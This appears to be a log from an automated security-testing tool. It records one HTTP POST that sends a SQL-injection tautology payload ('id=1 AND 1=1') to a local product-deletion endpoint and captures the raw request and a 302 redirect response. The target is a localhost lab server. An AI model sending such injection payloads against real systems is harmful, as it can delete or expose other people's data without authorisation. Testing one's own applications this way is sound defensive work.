# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-6
- **Identifier**: delete_sqli_tautology_true
- **Call ID**: 3KujNLICnsRohYqaYJ8ysPCe55c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: id=1 AND 1=1
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:8081/sku_delete.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_delete.php)
[info] request packet (267 bytes):
POST /sku_delete.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 14
Content-Type: application/x-www-form-urlencoded

id=1+AND+1%3D1
[info] remote 127.0.0.1:8081 is open
[info] dns: 295ns, connect: 224.403µs, server: 2.333079ms, total: 2.996505ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:202] saved to /home/djx/yakit-projects/temp/http-response-2671066163.txt
[info] response packet (202 bytes):
HTTP/1.1 302 Found
Date: Tue, 15 Dec 2026 12:51:45 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Location: sku_system.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
